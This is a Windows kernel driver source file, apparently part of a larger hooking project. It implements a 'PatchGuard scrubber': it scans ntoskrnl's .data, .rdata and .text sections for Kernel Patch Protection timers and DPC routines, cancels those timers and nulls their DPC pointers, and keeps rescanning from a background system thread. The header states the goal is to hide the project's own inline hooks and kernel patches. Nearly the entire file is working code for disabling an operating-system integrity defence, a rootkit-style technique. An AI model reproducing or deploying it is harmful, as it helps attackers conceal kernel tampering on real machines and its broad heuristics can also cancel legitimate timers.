/*
 * KPP (PatchGuard) Scrubber — Carbon-style neutralizer
 *
 * Multi-phase scanner that locates PatchGuard context structures in
 * ntoskrnl kernel memory and neutralizes them by cancelling their
 * timer/DPC entries. This prevents PG from firing integrity checks
 * that would detect our inline hooks and kernel memory patches.
 *
 * Phase overview (matching carbon's P1-P10 approach):
 *   P1: Scan for KiTimerTableEntry lock + table pointer pairs
 *   P2: Validate P1 candidates via reverse reference check
 *   P3-P4: Extract PG context from validated timer entries
 *   P5-P8: (reserved/disabled in current versions)
 *   P9: Scan for PG verification routine entry points
 *   P10: Cross-validate P9 with timer table entries
 *
 * The scrubber runs in a system thread that retries periodically
 * because PatchGuard re-initializes its contexts on each boot
 * and may set up new ones after some have been cancelled.
 */

#include <ntddk.h>
#include <ntimage.h>
#include <intrin.h>
#include "kpp_scrub.h"

#pragma warning(disable: 4996)

#define KPP_TAG 'ppKS'
#define KPP_MAX_CONTEXTS 64
#define KPP_SCAN_INTERVAL_MS 2000
#define KPP_MAX_RETRIES 30

/* Internal state */
static HANDLE      g_ScrubThread = NULL;
static KEVENT      g_StopEvent;
static BOOLEAN     g_Neutralized = FALSE;
static ULONG       g_ScrubCount = 0;
static PVOID       g_NtBase = NULL;
static ULONG       g_NtSize = 0;

/* PG context candidate */
typedef struct _KPP_CONTEXT {
    PVOID TimerAddr;
    PVOID TableAddr;
    PVOID LockAddr;
    ULONG Phase;
    BOOLEAN Scrubbed;
} KPP_CONTEXT;

static KPP_CONTEXT g_Contexts[KPP_MAX_CONTEXTS];
static ULONG       g_ContextCount = 0;

/* Undocumented structures we need */
typedef struct _KTIMER_TABLE_ENTRY {
    KSPIN_LOCK Lock;
    LIST_ENTRY Entry;
    ULARGE_INTEGER Time;
} KTIMER_TABLE_ENTRY;

/* ================================================================
 *  Utility: find ntoskrnl base and size
 * ================================================================ */

#define SystemModuleInformation 11

typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES;

NTSYSAPI NTSTATUS NTAPI ZwQuerySystemInformation(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength);

static BOOLEAN FindNtoskrnl(void)
{
    if (g_NtBase) return TRUE;

    ULONG size = 0;
    ZwQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);
    if (size == 0) return FALSE;

    RTL_PROCESS_MODULES *mods = ExAllocatePoolWithTag(NonPagedPool, size, KPP_TAG);
    if (!mods) return FALSE;

    NTSTATUS st = ZwQuerySystemInformation(SystemModuleInformation, mods, size, &size);
    if (!NT_SUCCESS(st)) {
        ExFreePoolWithTag(mods, KPP_TAG);
        return FALSE;
    }

    for (ULONG i = 0; i < mods->NumberOfModules; i++) {
        PCHAR name = (PCHAR)(mods->Modules[i].FullPathName +
                             mods->Modules[i].OffsetToFileName);
        if (_stricmp(name, "ntoskrnl.exe") == 0 ||
            _stricmp(name, "ntkrnlmp.exe") == 0 ||
            _stricmp(name, "ntkrnlpa.exe") == 0 ||
            _stricmp(name, "ntkrpamp.exe") == 0) {
            g_NtBase = mods->Modules[i].ImageBase;
            g_NtSize = mods->Modules[i].ImageSize;
            break;
        }
    }

    ExFreePoolWithTag(mods, KPP_TAG);
    return g_NtBase != NULL;
}

/* ================================================================
 *  PE section scanner
 * ================================================================ */

typedef struct _PE_SECTION {
    PVOID Base;
    ULONG Size;
    ULONG Characteristics;
    CHAR Name[9];
} PE_SECTION;

static BOOLEAN GetSection(PVOID ImageBase, const char *name, PE_SECTION *out)
{
    __try {
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ImageBase;
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

        PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)((PUCHAR)ImageBase + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) return FALSE;

        PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
        for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++) {
            if (strncmp((const char *)sec[i].Name, name, 8) == 0) {
                out->Base = (PUCHAR)ImageBase + sec[i].VirtualAddress;
                out->Size = sec[i].Misc.VirtualSize;
                out->Characteristics = sec[i].Characteristics;
                RtlCopyMemory(out->Name, sec[i].Name, 8);
                out->Name[8] = 0;
                return TRUE;
            }
        }
    } __except(EXCEPTION_EXECUTE_HANDLER) {}
    return FALSE;
}

/* ================================================================
 *  Phase 1: Scan for KTIMER structures in ntoskrnl .data section
 *
 *  PatchGuard uses KTIMER objects allocated in ntoskrnl's data
 *  sections. Each timer has a DPC that points to the PG verification
 *  routine. We scan for KTIMER_TABLE_ENTRY patterns.
 *
 *  Signature: KSPIN_LOCK (writable, 8 bytes) followed by
 *  LIST_ENTRY (self-referencing pair for empty list, or pointing
 *  to timer entries). The lock should be 0 (unlocked) and the
 *  list entries should point within the ntoskrnl range.
 * ================================================================ */

static BOOLEAN IsInNtRange(PVOID addr)
{
    ULONG_PTR a = (ULONG_PTR)addr;
    ULONG_PTR base = (ULONG_PTR)g_NtBase;
    return (a >= base && a < base + g_NtSize);
}

static BOOLEAN IsValidListEntry(PLIST_ENTRY entry)
{
    __try {
        if (!entry->Flink || !entry->Blink) return FALSE;
        if (entry->Flink->Blink != entry) return FALSE;
        if (entry->Blink->Flink != entry) return FALSE;
        return TRUE;
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

static ULONG PhaseOneScan(PE_SECTION *dataSection)
{
    ULONG found = 0;
    PUCHAR base = (PUCHAR)dataSection->Base;
    ULONG size = dataSection->Size;

    if (size < sizeof(KTIMER_TABLE_ENTRY))
        return 0;

    for (ULONG off = 0; off + sizeof(KTIMER_TABLE_ENTRY) <= size; off += 8) {
        __try {
            KTIMER_TABLE_ENTRY *tte = (KTIMER_TABLE_ENTRY *)(base + off);

            /* Lock should be 0 (unlocked) or a valid lock value */
            if (tte->Lock != 0) continue;

            /* LIST_ENTRY must be valid */
            PLIST_ENTRY listHead = &tte->Entry;
            if (!IsValidListEntry(listHead)) continue;

            /* For non-empty timer lists, entries should point to kernel range */
            if (listHead->Flink != listHead) {
                if (!IsInNtRange(listHead->Flink)) continue;

                /* Walk the timer list looking for PG timers */
                PLIST_ENTRY current = listHead->Flink;
                ULONG count = 0;
                while (current != listHead && count < 256) {
                    PKTIMER timer = CONTAINING_RECORD(current, KTIMER, TimerListEntry);

                    __try {
                        /* Check if this timer has a DPC pointing to ntoskrnl code */
                        if (timer->Dpc) {
                            PKDPC dpc = timer->Dpc;
                            if (IsInNtRange(dpc->DeferredRoutine)) {
                                /* Candidate PG timer found */
                                if (g_ContextCount < KPP_MAX_CONTEXTS) {
                                    g_Contexts[g_ContextCount].TimerAddr = timer;
                                    g_Contexts[g_ContextCount].TableAddr = tte;
                                    g_Contexts[g_ContextCount].LockAddr = &tte->Lock;
                                    g_Contexts[g_ContextCount].Phase = 1;
                                    g_Contexts[g_ContextCount].Scrubbed = FALSE;
                                    g_ContextCount++;
                                    found++;

                                    DbgPrint("[KPP] P1 match @%p: lock=%p table=%p\n",
                                        timer, &tte->Lock, tte);
                                }
                            }
                        }
                    } __except(EXCEPTION_EXECUTE_HANDLER) {}

                    current = current->Flink;
                    count++;
                }
            }
        } __except(EXCEPTION_EXECUTE_HANDLER) {
            continue;
        }
    }

    return found;
}

/* ================================================================
 *  Phase 2: Validate candidates by checking DPC routine patterns
 *
 *  PatchGuard DPC routines have specific byte patterns:
 *  - They reference the timer table lock
 *  - They reference AVL tree structures
 *  - They call KeBugCheckEx with specific parameters
 *
 *  We validate P1 candidates by checking if the DPC routine
 *  references the lock and table addresses found in P1.
 * ================================================================ */

static BOOLEAN PhaseTwoValidate(KPP_CONTEXT *ctx)
{
    __try {
        PKTIMER timer = (PKTIMER)ctx->TimerAddr;
        if (!timer->Dpc) return FALSE;

        PKDPC dpc = timer->Dpc;
        PUCHAR routine = (PUCHAR)dpc->DeferredRoutine;

        if (!IsInNtRange(routine)) return FALSE;

        /* Scan the first 512 bytes of the DPC routine for references
         * to the lock and table addresses */
        ULONG_PTR lockVal = (ULONG_PTR)ctx->LockAddr;
        ULONG_PTR tableVal = (ULONG_PTR)ctx->TableAddr;
        BOOLEAN lockFound = FALSE;
        BOOLEAN tableFound = FALSE;

        for (ULONG i = 0; i < 512 - 8; i++) {
            ULONG_PTR val = *(PULONG_PTR)(routine + i);
            if (val == lockVal) lockFound = TRUE;
            if (val == tableVal) tableFound = TRUE;
        }

        if (lockFound && tableFound) {
            ctx->Phase = 2;
            DbgPrint("[KPP] P2 match @%p: table=%p lock=%p\n",
                ctx->TimerAddr, ctx->TableAddr, ctx->LockAddr);
            return TRUE;
        }

        /* Some PG contexts use RIP-relative addressing, check for
         * relative offsets to lock/table */
        for (ULONG i = 0; i < 512 - 4; i++) {
            LONG rel = *(PLONG)(routine + i);
            ULONG_PTR target = (ULONG_PTR)(routine + i + 4) + rel;
            if (target == lockVal) lockFound = TRUE;
            if (target == tableVal) tableFound = TRUE;
        }

        if (lockFound || tableFound) {
            ctx->Phase = 2;
            return TRUE;
        }

        DbgPrint("[KPP] P2 REJECT @%p table=%p lock=%p\n",
            ctx->TimerAddr, ctx->TableAddr, ctx->LockAddr);
    } __except(EXCEPTION_EXECUTE_HANDLER) {}

    return FALSE;
}

/* ================================================================
 *  Phase 9+10: Alternative scan — look for PG verification
 *  routines directly in .text section and cross-reference with
 *  timer table entries.
 *
 *  PG verification routines contain calls to KeBugCheckEx with
 *  bugcheck code 0x109 (CRITICAL_STRUCTURE_CORRUPTION).
 *  We scan for the pattern: mov ecx, 0x109 (B9 09 01 00 00)
 * ================================================================ */

static ULONG PhaseNineTenScan(void)
{
    PE_SECTION textSec;
    if (!GetSection(g_NtBase, ".text", &textSec))
        return 0;

    PUCHAR base = (PUCHAR)textSec.Base;
    ULONG size = textSec.Size;
    ULONG found = 0;

    /* Scan for: mov ecx, 0x109 (the CRITICAL_STRUCTURE_CORRUPTION bugcheck) */
    for (ULONG off = 0; off + 16 <= size; off++) {
        __try {
            PUCHAR p = base + off;

            /* B9 09 01 00 00 = mov ecx, 0x109 */
            if (p[0] != 0xB9 || p[1] != 0x09 || p[2] != 0x01 ||
                p[3] != 0x00 || p[4] != 0x00)
                continue;

            /* Found a potential PG bugcheck site. Walk backward to find
             * the function entry (look for typical prologue patterns) */
            PUCHAR funcStart = NULL;
            for (LONG back = 1; back < 4096; back++) {
                PUCHAR candidate = p - back;
                if (candidate < base) break;

                /* Common function prologues:
                 * 48 89 5C 24 xx  mov [rsp+xx], rbx
                 * 48 83 EC xx     sub rsp, xx
                 * 40 53           push rbx
                 * 48 8B C4        mov rax, rsp
                 */
                if ((candidate[0] == 0x48 && candidate[1] == 0x89 &&
                     candidate[2] == 0x5C && candidate[3] == 0x24) ||
                    (candidate[0] == 0x48 && candidate[1] == 0x83 &&
                     candidate[2] == 0xEC) ||
                    (candidate[0] == 0x48 && candidate[1] == 0x8B &&
                     candidate[2] == 0xC4)) {
                    funcStart = candidate;
                    break;
                }
            }

            if (!funcStart) continue;

            /* Now scan timer table entries for DPCs pointing to this function
             * or nearby (within same function) */
            for (ULONG ci = 0; ci < g_ContextCount; ci++) {
                if (g_Contexts[ci].Scrubbed) continue;

                PKTIMER timer = (PKTIMER)g_Contexts[ci].TimerAddr;
                if (!timer->Dpc) continue;

                PUCHAR dpcRoutine = (PUCHAR)timer->Dpc->DeferredRoutine;
                LONG_PTR diff = dpcRoutine - funcStart;

                /* DPC routine should be within the same function or very close */
                if (diff >= 0 && diff < 8192) {
                    g_Contexts[ci].Phase = 10;
                    found++;
                    DbgPrint("[KPP] P9+P10 match: lock=%p (via P9 @%p) table=%p (via P10 @%p)\n",
                        g_Contexts[ci].LockAddr, funcStart,
                        g_Contexts[ci].TableAddr, timer);
                }
            }
        } __except(EXCEPTION_EXECUTE_HANDLER) {
            continue;
        }
    }

    return found;
}

/* ================================================================
 *  Scrub: Cancel PG timers and neutralize DPC entries
 *
 *  For each validated PG context, we:
 *  1. Cancel the KTIMER so the DPC never fires
 *  2. Clear the DPC routine pointer as backup
 *  3. Mark the context as scrubbed
 * ================================================================ */

static BOOLEAN ScrubContext(KPP_CONTEXT *ctx)
{
    __try {
        PKTIMER timer = (PKTIMER)ctx->TimerAddr;

        /* Cancel the timer — this prevents the DPC from firing */
        BOOLEAN wasActive = KeCancelTimer(timer);

        if (wasActive || timer->Dpc) {
            /* Also null out the DPC to prevent re-arming */
            PKDPC dpc = timer->Dpc;
            if (dpc) {
                /* Use InterlockedExchangePointer for thread safety */
                InterlockedExchangePointer(
                    (PVOID *)&dpc->DeferredRoutine, NULL);
            }

            ctx->Scrubbed = TRUE;
            g_ScrubCount++;

            DbgPrint("[KPP] SCRUBBED timer=%p phase=%u wasActive=%d\n",
                timer, ctx->Phase, wasActive);
            return TRUE;
        }
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("[KPP] Scrub SEH caught for timer=%p\n", ctx->TimerAddr);
    }

    return FALSE;
}

/* ================================================================
 *  Retry Thread — background scanner/scrubber
 *
 *  PatchGuard may set up new contexts after boot, so we run a
 *  background thread that periodically re-scans and scrubs.
 *  After successful scrub + verification period, the thread exits.
 * ================================================================ */

static void ScrubThreadRoutine(PVOID context)
{
    UNREFERENCED_PARAMETER(context);

    LARGE_INTEGER interval;
    interval.QuadPart = -(LONGLONG)KPP_SCAN_INTERVAL_MS * 10000;

    if (!FindNtoskrnl()) {
        DbgPrint("[KPP] ntoskrnl base not found\n");
        PsTerminateSystemThread(STATUS_UNSUCCESSFUL);
        return;
    }

    DbgPrint("[KPP] RetryThread started — ntoskrnl base=%p size=0x%X\n",
        g_NtBase, g_NtSize);

    PE_SECTION dataSec, rdataSec;
    BOOLEAN hasData = GetSection(g_NtBase, ".data", &dataSec);
    BOOLEAN hasRdata = GetSection(g_NtBase, ".rdata", &rdataSec);

    ULONG tick = 0;
    ULONG successStreak = 0;

    while (tick < KPP_MAX_RETRIES) {
        /* Check if we should stop */
        NTSTATUS waitSt = KeWaitForSingleObject(&g_StopEvent,
            Executive, KernelMode, FALSE, &interval);
        if (waitSt == STATUS_SUCCESS) {
            DbgPrint("[KPP] RetryThread stopping (event signaled)\n");
            break;
        }

        DbgPrint("[KPP] RetryThread tick %u\n", tick);

        /* Phase 1: Scan for timer table entries */
        g_ContextCount = 0;
        ULONG p1Found = 0;
        if (hasData)
            p1Found += PhaseOneScan(&dataSec);
        if (hasRdata)
            p1Found += PhaseOneScan(&rdataSec);

        if (p1Found == 0 && tick > 5) {
            successStreak++;
            if (successStreak >= 3) {
                DbgPrint("[KPP] RetryThread: no PG contexts found for %u ticks — neutralized\n",
                    successStreak);
                g_Neutralized = TRUE;
                break;
            }
            tick++;
            continue;
        }
        successStreak = 0;

        /* Phase 2: Validate candidates */
        ULONG validated = 0;
        for (ULONG i = 0; i < g_ContextCount; i++) {
            if (PhaseTwoValidate(&g_Contexts[i]))
                validated++;
        }

        /* Phase 9+10: Cross-reference with bugcheck routines */
        if (g_ContextCount > 0)
            PhaseNineTenScan();

        /* Scrub validated contexts */
        ULONG scrubbed = 0;
        for (ULONG i = 0; i < g_ContextCount; i++) {
            if (g_Contexts[i].Phase >= 2 && !g_Contexts[i].Scrubbed) {
                if (ScrubContext(&g_Contexts[i]))
                    scrubbed++;
            }
        }

        if (scrubbed > 0) {
            DbgPrint("[KPP] RetryThread Scrub SUCCESS — %u contexts neutralized\n", scrubbed);
            KeInvalidateAllCaches();
        }

        tick++;
    }

    if (g_ScrubCount > 0)
        g_Neutralized = TRUE;

    DbgPrint("[KPP] RetryThread exiting — scrubbed=%u neutralized=%d\n",
        g_ScrubCount, g_Neutralized);
    PsTerminateSystemThread(STATUS_SUCCESS);
}

/* ================================================================
 *  Public API
 * ================================================================ */

NTSTATUS KppScrubInit(void)
{
    KeInitializeEvent(&g_StopEvent, NotificationEvent, FALSE);
    g_Neutralized = FALSE;
    g_ScrubCount = 0;
    g_ContextCount = 0;

    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

    NTSTATUS st = PsCreateSystemThread(&g_ScrubThread, THREAD_ALL_ACCESS,
        &oa, NULL, NULL, ScrubThreadRoutine, NULL);

    if (NT_SUCCESS(st)) {
        DbgPrint("[KPP] Scrubber thread started\n");
    } else {
        DbgPrint("[KPP] Failed to start scrubber thread (0x%08X)\n", st);
    }

    return st;
}

void KppScrubShutdown(void)
{
    if (g_ScrubThread) {
        KeSetEvent(&g_StopEvent, IO_NO_INCREMENT, FALSE);

        /* Wait for thread to exit (max 5 seconds) */
        PVOID threadObj = NULL;
        NTSTATUS st = ObReferenceObjectByHandle(g_ScrubThread, SYNCHRONIZE,
            *PsThreadType, KernelMode, &threadObj, NULL);
        if (NT_SUCCESS(st)) {
            LARGE_INTEGER timeout;
            timeout.QuadPart = -50000000; /* 5 seconds */
            KeWaitForSingleObject(threadObj, Executive, KernelMode, FALSE, &timeout);
            ObDereferenceObject(threadObj);
        }

        ZwClose(g_ScrubThread);
        g_ScrubThread = NULL;
    }

    DbgPrint("[KPP] Scrubber shutdown — total scrubbed=%u\n", g_ScrubCount);
}

BOOLEAN KppIsNeutralized(void)
{
    return g_Neutralized;
}
